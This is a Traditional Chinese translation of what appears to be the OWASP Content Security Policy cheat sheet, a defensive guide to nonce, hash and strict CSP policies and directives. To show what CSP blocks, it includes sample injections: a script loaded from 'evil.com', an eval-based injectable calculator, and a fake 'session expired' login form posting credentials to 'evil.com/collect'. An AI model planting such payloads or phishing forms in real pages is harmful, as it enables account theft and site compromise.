# 內容安全政策 Cheat Sheet

## 簡介

本文提出一種將__縱深防禦（defense in depth）__概念整合到網頁應用程式用戶端的方式。透過由伺服器注入 Content-Security-Policy（CSP）標頭，瀏覽器就能得知並有能力保護使用者，免於將內容載入目前所瀏覽頁面的動態呼叫。

## 背景

XSS（跨站腳本，Cross-Site Scripting）、點擊劫持（clickjacking）與跨站洩漏（cross-site leak）漏洞的增加，需要採取更具__縱深防禦__的安全做法。

### 防禦 XSS

CSP 以下列方式防禦 XSS 攻擊：

#### 1. 限制內嵌腳本

藉由防止頁面執行內嵌腳本，像是注入

```html
<script>document.body.innerHTML='defaced'</script>
```

 這類攻擊將會無法得逞。

#### 2. 限制遠端腳本

藉由防止頁面從任意伺服器載入腳本，像是注入

```html
<script src="https://evil.com/hacked.js"></script>
```

這類攻擊將會無法得逞。

#### 3. 限制不安全的 JavaScript

藉由防止頁面執行 `eval` 這類將文字轉為 JavaScript 的函式，網站就能避開像下面這樣的漏洞：

```js
// A Simple Calculator
var op1 = getUrlParameter("op1");
var op2 = getUrlParameter("op2");
var sum = eval(`${op1} + ${op2}`);
console.log(`The sum is: ${sum}`);
```

#### 4. 限制表單提交

藉由限制你網站上的 HTML 表單可以將資料提交到何處，注入釣魚表單也將無法得逞。

```html
<form method="POST" action="https://evil.com/collect">
<h3>Session expired! Please login again.</h3>
<label>Username</label>
<input type="text" name="username"/>

<label>Password</label>
<input type="password" name="pass"/>

<input type="Submit" value="Login"/>
</form>
```

#### 5. 限制物件

而藉由限制 HTML 的 [object](https://developer.mozilla.org/en-US/docs/Web/HTML/Element/object) 標籤，攻擊者也將無法在頁面上注入惡意的 flash／Java／其他舊式可執行檔。

### 防禦框架嵌入（framing）攻擊

點擊劫持，以及某些瀏覽器旁路攻擊（xs-leaks）的變種，需要惡意網站將目標網站載入到框架中。

過去這項工作是由 `X-Frame-Options` 標頭負責，但它已被 `frame-ancestors` CSP 指令取代而過時。

### 縱深防禦

強大的 CSP 能為各類漏洞（特別是 XSS）提供有效的__第二層__保護。雖然 CSP 無法防止網頁應用程式*含有*漏洞，但它能讓攻擊者更難利用這些漏洞。

即使是完全靜態、不接受任何使用者輸入的網站，也可以使用 CSP 來強制使用[子資源完整性（Subresource Integrity，SRI）](https://developer.mozilla.org/en-US/docs/Web/Security/Subresource_Integrity)。如果託管 JavaScript 檔案的第三方網站之一（例如分析腳本）遭到入侵，這有助於防止惡意程式碼被載入到網站上。

話雖如此，CSP__不應__被當作對抗 XSS 的唯一防禦機制。你仍必須遵循良好的開發實務，例如[跨站腳本防範 Cheat Sheet](Cross_Site_Scripting_Prevention_Cheat_Sheet.md) 中所述的做法，再於其上部署 CSP 作為額外的安全層。

## 政策傳遞

你可以用三種方式將內容安全政策傳遞到你的網站。

### 1. Content-Security-Policy 標頭

從你的網頁伺服器送出 Content-Security-Policy HTTP 回應標頭。

```text
Content-Security-Policy: ...
```

使用標頭是首選的方式，並支援完整的 CSP 功能集。請在所有 HTTP 回應中送出它，而不只是首頁。

這是 W3C 規格的標準標頭。Firefox 23+、Chrome 25+ 與 Opera 19+ 皆支援。

### 2. Content-Security-Policy-Report-Only 標頭

使用 `Content-Security-Policy-Report-Only`，你可以傳遞一個不會被強制執行的 CSP。

```text
Content-Security-Policy-Report-Only: ...
```

儘管如此，違規報告仍會被輸出到主控台，並且在使用 `report-to` 與 `report-uri` 指令時傳送到違規端點。

這也是 W3C 規格的標準標頭。Firefox 23+、Chrome 25+ 與 Opera 19+ 皆支援，此時政策是非阻擋式的（「fail open」），並會將報告傳送到由 `report-uri`（或較新的 `report-to`）指令指定的 URL。這經常被用作以阻擋模式（「fail closed」）使用 CSP 之前的前置步驟。

瀏覽器完全支援網站同時使用 `Content-Security-Policy` 與 `Content-Security-Policy-Report-Only`，不會有任何問題。例如，這種模式可用來執行嚴格的 `Report-Only` 政策（以取得大量違規報告），同時維持較寬鬆的強制執行政策（以避免破壞網站的正常功能）。

### 3. Content-Security-Policy Meta 標籤

有時你無法使用 Content-Security-Policy 標頭，例如，你將 HTML 檔案部署在標頭不受你控制的 CDN 上。

在這種情況下，你仍可以藉由在 HTML 標記中指定 `http-equiv` meta 標籤來使用 CSP，如下所示：

```html
<meta http-equiv="Content-Security-Policy" content="...">
```

幾乎所有功能仍然受到支援，包括完整的 XSS 防禦。然而，你將無法使用[框架嵌入保護](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors)、[沙箱（sandboxing）](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/sandbox)，或 [CSP 違規記錄端點](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/report-to)。

### 警告

__請勿__使用 `X-Content-Security-Policy` 或 `X-WebKit-CSP`。它們的實作已過時（自 Firefox 23、Chrome 25 起）、功能有限、不一致，而且錯誤多得驚人。

## CSP 類型（細粒度／以允許清單為基礎，或嚴格）

關於允許清單弱點的原始研究，請參閱 [CSP Is Dead, Long Live CSP!](https://research.google/pubs/csp-is-dead-long-live-csp-on-the-insecurity-of-whitelists-and-the-future-of-content-security-policy/)。

建立 CSP 的原始機制是建立允許清單（allow-list），用來定義在 HTML 頁面脈絡中被允許的內容與來源。

然而，目前領先的實務做法是建立「嚴格」（Strict）的 CSP，它更容易部署，也更安全，因為較不容易被繞過。

## 嚴格 CSP

嚴格 CSP 可以使用[下方列出的 Fetch 指令](#fetch-directives)中的少數細粒度指令，搭配以下兩種機制之一來建立：

- 以 nonce 為基礎
- 以雜湊（hash）為基礎

也可以選擇性地使用 `strict-dynamic` 指令，讓嚴格 CSP 更容易實作。

以下各節將提供這些機制的基本指引，但強烈建議遵循 Google 針對建立嚴格 CSP 的詳細且有條理的說明：

__[Mitigate cross-site scripting (XSS) with a strict Content Security Policy (CSP)](https://web.dev/strict-csp/)__

### 以 Nonce 為基礎

Nonce 是你為每個 HTTP 回應產生的唯一、一次性使用的隨機值，並加入 Content-Security-Policy 標頭中，如下所示：

```js
const nonce = uuid.v4();
scriptSrc += ` 'nonce-${nonce}'`;
```

接著你會將這個 nonce 傳給你的視圖（view）（使用 nonce 需要非靜態的 HTML），並轉譯出看起來像這樣的 script 標籤：

```html
<script nonce="<%= nonce %>">
    ...
</script>
```

#### 警告

__不要__建立一個會把所有 script 標籤取代為「script nonce=...」的中介軟體（middleware），因為攻擊者注入的腳本也會因此取得 nonce。你需要真正的 HTML 範本引擎才能使用 nonce。

### 雜湊

當需要內嵌腳本時，`script-src 'hash_algo-hash'` 是另一個只允許特定腳本執行的選項。

```text
Content-Security-Policy: script-src 'sha256-V2kaaafImTjn8RQTWZmF4IfGfQ7Qsqsw9GWaFjzFNPg='
```

要取得雜湊值，請在 Google Chrome 開發者工具中查看像這樣的違規訊息：

> ❌ Refused to execute inline script because it violates the following Content Security Policy directive: "..." Either the 'unsafe-inline' keyword, a hash (__'sha256-V2kaaafImTjn8RQTWZmF4IfGfQ7Qsqsw9GWaFjzFNPg='__), or a nonce...

你也可以使用這個[雜湊產生器](https://report-uri.com/home/hash)。這是使用雜湊的一個很好的[範例](https://csp.withgoogle.com/docs/faq.html#static-content)。

#### 注意

使用雜湊可能是有風險的做法。如果你更動 script 標籤內的*任何東西*（即使是空白字元），例如格式化你的程式碼，雜湊就會不同，腳本也就不會被轉譯。

### strict-dynamic

`strict-dynamic` 指令可作為嚴格 CSP 的一部分，與雜湊或 nonce 搭配使用。

如果一個具有正確雜湊或 nonce 的腳本區塊，會建立額外的 DOM 元素並在其中執行 JS，`strict-dynamic` 會告訴瀏覽器也信任這些元素，而不必為每一個元素明確加入 nonce 或雜湊。

請注意，雖然 `strict-dynamic` 是 CSP level 3 的功能，但 CSP level 3 在常見的現代瀏覽器中已獲得非常廣泛的支援。

更多細節請參閱 [strict-dynamic 的用法](https://w3c.github.io/webappsec-csp/#strict-dynamic-usage)。

## 詳細的 CSP 指令

有多種類型的指令讓開發人員能夠細緻地控制政策的流向。請注意，建立過於細緻或過於寬鬆的非嚴格政策，很可能導致被繞過並失去保護。

### Fetch 指令

Fetch 指令告訴瀏覽器要信任哪些位置，並從那裡載入資源。

大多數 fetch 指令都有特定的[w3 所規定的後備（fallback）清單](https://www.w3.org/TR/CSP3/#directive-fallback-list)。這份清單讓你能細緻地控制腳本、圖片、檔案等的來源。

- `child-src` 讓開發人員控制巢狀瀏覽情境（nested browsing context）與 worker 執行情境。
- `connect-src` 提供對 fetch 請求、XHR、eventsource、beacon 與 websocket 連線的控制。
- `font-src` 指定從哪些 URL 載入字型。
- `img-src` 指定可以從哪些 URL 載入圖片。
- `manifest-src` 指定可以從哪些 URL 載入應用程式資訊清單（manifest）。
- `media-src` 指定可以從哪些 URL 載入視訊、音訊與文字軌（text track）資源。
- `prefetch-src` 曾是用於 prefetch／prerender 資源 URL 的實驗性指令。它已從 __CSP Level 3 規格中移除__，且現代瀏覽器會忽略它，請勿依賴它來防禦。請改用標準的 fetch 指令來限制腳本、樣式與預設的擷取。
- `object-src` 指定可以從哪些 URL 載入外掛程式。
- `script-src` 指定可以從哪些位置執行腳本。它是其他類腳本指令的後備指令。
    - `script-src-elem` 控制腳本請求與區塊可以從哪些位置執行。
    - `script-src-attr` 控制事件處理常式的執行。
- `style-src` 控制樣式從何處套用到文件。這包括 `<link>` 元素、`@import` 規則，以及源自 `Link` HTTP 回應標頭欄位的請求。
    - `style-src-elem` 控制內嵌屬性以外的樣式。
    - `style-src-attr` 控制樣式屬性。
- `default-src` 是其他 fetch 指令的後備指令。已指定的指令不會繼承，但未指定的指令會退回使用 `default-src` 的值。

### 文件指令

文件指令告訴瀏覽器，政策所套用之文件的屬性。

- `base-uri` 指定 `<base>` 元素可使用的 URL。
- `plugin-types` 已[從 CSP 規格中移除](https://bugs.webkit.org/show_bug.cgi?id=220724)。請勿依賴它來強制內容類型。不需要嵌入物件時，請使用 `object-src 'none'`，如[嚴格政策範例](#strict-policy)所示。
- `sandbox` 限制頁面的動作，例如提交表單。
    - 只有在與請求標頭 `Content-Security-Policy` 一起使用時才適用。
    - 不為此指令指定值，會啟用所有沙箱限制。`Content-Security-Policy: sandbox;`
    - [沙箱語法](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/sandbox#Syntax)

### 導覽指令

導覽指令告訴瀏覽器，文件可以導覽到哪些位置，或可以從哪些位置被嵌入。

- `form-action` 限制表單可以提交到哪些 URL。
- `frame-ancestors` 限制哪些 URL 可以在 `<frame>`、`<iframe>`、`<object>`、`<embed>` 或 `<applet>` 元素內嵌入所請求的資源。
    - 如果在 `<meta>` 標籤中指定此指令，該指令會被忽略。
    - 此指令不會退回使用 `default-src` 指令。
    - 此指令使 `X-Frame-Options` 過時，且使用者代理程式（user agent）會忽略它。

### 報告指令

報告指令會將被阻止行為的違規情形傳送到指定的位置。這些指令本身沒有任何作用，且必須依賴其他指令。

- `report-to`（CSP Level 3，與 [Reporting API](https://developer.mozilla.org/en-US/docs/Web/API/Reporting_API) 一起使用）是__目前主要的__報告指令。它參照在 [Reporting-Endpoints 回應標頭](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Reporting-Endpoints#syntax)中定義的端點名稱，該標頭使用以逗號分隔的 `name="URL"` 項目。舊版的 `Report-To` 標頭則改用 JSON。
    - [MDN report-to 文件](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/report-to)
- `report-uri` 已被 CSP Level 3 __棄用__，由 `report-to` 取代。它接受一個接收報告的 URI。
    - 格式：`Content-Security-Policy: report-uri https://example.com/csp-reports`

為了向後相容，請同時宣告這兩個指令。支援 `report-to` 的瀏覽器會使用它並忽略 `report-uri`；較舊的瀏覽器則退回使用 `report-uri`。一旦不再需要支援舊版瀏覽器，就可以移除 `report-uri`。

### 特殊的指令來源

| 值               | 說明                                                                        |
|------------------|-----------------------------------------------------------------------------|
| 'none'           | 沒有任何 URL 符合。                                                         |
| 'self'           | 指具有相同協定與連接埠號碼的來源網站。                                      |
| 'unsafe-inline'  | 允許使用內嵌腳本或樣式。                                                    |
| 'unsafe-eval'    | 允許在腳本中使用 eval。                                                     |

為了更了解指令來源如何運作，請參閱 [w3c 的來源清單](https://w3c.github.io/webappsec-csp/#framework-directive-source-list)。

## CSP 範例政策

### 嚴格政策

嚴格政策的作用，是防禦傳統的儲存型、反射型，以及部分 DOM 型 XSS 攻擊，應該是任何試圖實作 CSP 的團隊的最佳目標。

如上所述，Google 已經設立了詳細且有條理的[說明](https://web.dev/strict-csp)，教你如何建立嚴格 CSP。

根據那些說明，可以使用以下兩種政策之一來套用嚴格政策：

#### 以 Nonce 為基礎的嚴格政策

```text
Content-Security-Policy:
  script-src 'nonce-{RANDOM}' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
```

#### 以雜湊為基礎的嚴格政策

```text
Content-Security-Policy:
  script-src 'sha256-{HASHED_INLINE_SCRIPT}' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
```

### 基本的非嚴格 CSP 政策

如果無法建立嚴格政策，可以使用這個政策，它能防止跨站框架嵌入與跨站表單提交。它只會允許所有預設層級指令使用來源網域的資源，且不允許內嵌腳本／樣式執行。

如果你的應用程式在這些限制下仍能運作，它會大幅縮小你的攻擊面，且適用於大多數現代瀏覽器。

最基本的政策假設：

- 所有資源都由與文件相同的網域託管。
- 腳本與樣式資源沒有內嵌或 eval。
- 其他網站不需要以框架嵌入此網站。
- 沒有對外部網站的表單提交。

```text
Content-Security-Policy: default-src 'self'; frame-ancestors 'self'; form-action 'self';
```

若要進一步收緊，可以套用以下政策：

```text
Content-Security-Policy: default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; frame-ancestors 'self'; form-action 'self';
```

這個政策允許來自相同來源的圖片、腳本、AJAX 與 CSS，且不允許載入任何其他資源（例如 object、frame、media 等）。

### 升級不安全的請求

如果開發人員正在從 HTTP 遷移到 HTTPS，以下指令可確保所有請求都透過 HTTPS 傳送，且不會退回 HTTP：

```text
Content-Security-Policy: upgrade-insecure-requests;
```

### 防範框架嵌入攻擊（點擊劫持、跨站洩漏）

- 若要防止你的內容被任何方式嵌入框架，請使用：
    - `Content-Security-Policy: frame-ancestors 'none';`
- 若要允許網站本身嵌入，請使用：
    - `Content-Security-Policy: frame-ancestors 'self';`
- 若要允許受信任的網域嵌入，請這樣做：
    - `Content-Security-Policy: frame-ancestors trusted.com;`

### 重構內嵌程式碼

當 `default-src` 或 `script-src*` 指令生效時，CSP 預設會停用放在 HTML 原始碼中的任何內嵌 JavaScript 程式碼，例如這樣：

```javascript
<script>
var foo = "314"
<script>
```

內嵌程式碼可以移到單獨的 JavaScript 檔案中，頁面中的程式碼就會變成：

```javascript
<script src="app.js">
</script>
```

其中 `app.js` 包含 `var foo = "314"` 這段程式碼。

內嵌程式碼的限制同樣適用於 `inline event handlers`（內嵌事件處理常式），所以下列寫法在 CSP 下會被阻擋：

```html
<button id="button1" onclick="doSomething()">
```

這應該改用 `addEventListener` 呼叫來取代：

```javascript
document.getElementById("button1").addEventListener('click', doSomething);
```

## 參考資料

- [W3C Content Security Policy Level 3](https://www.w3.org/TR/CSP3/)
- [MDN Content-Security-Policy header](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy)
- [Strict CSP deployment guidance](https://web.dev/articles/strict-csp)
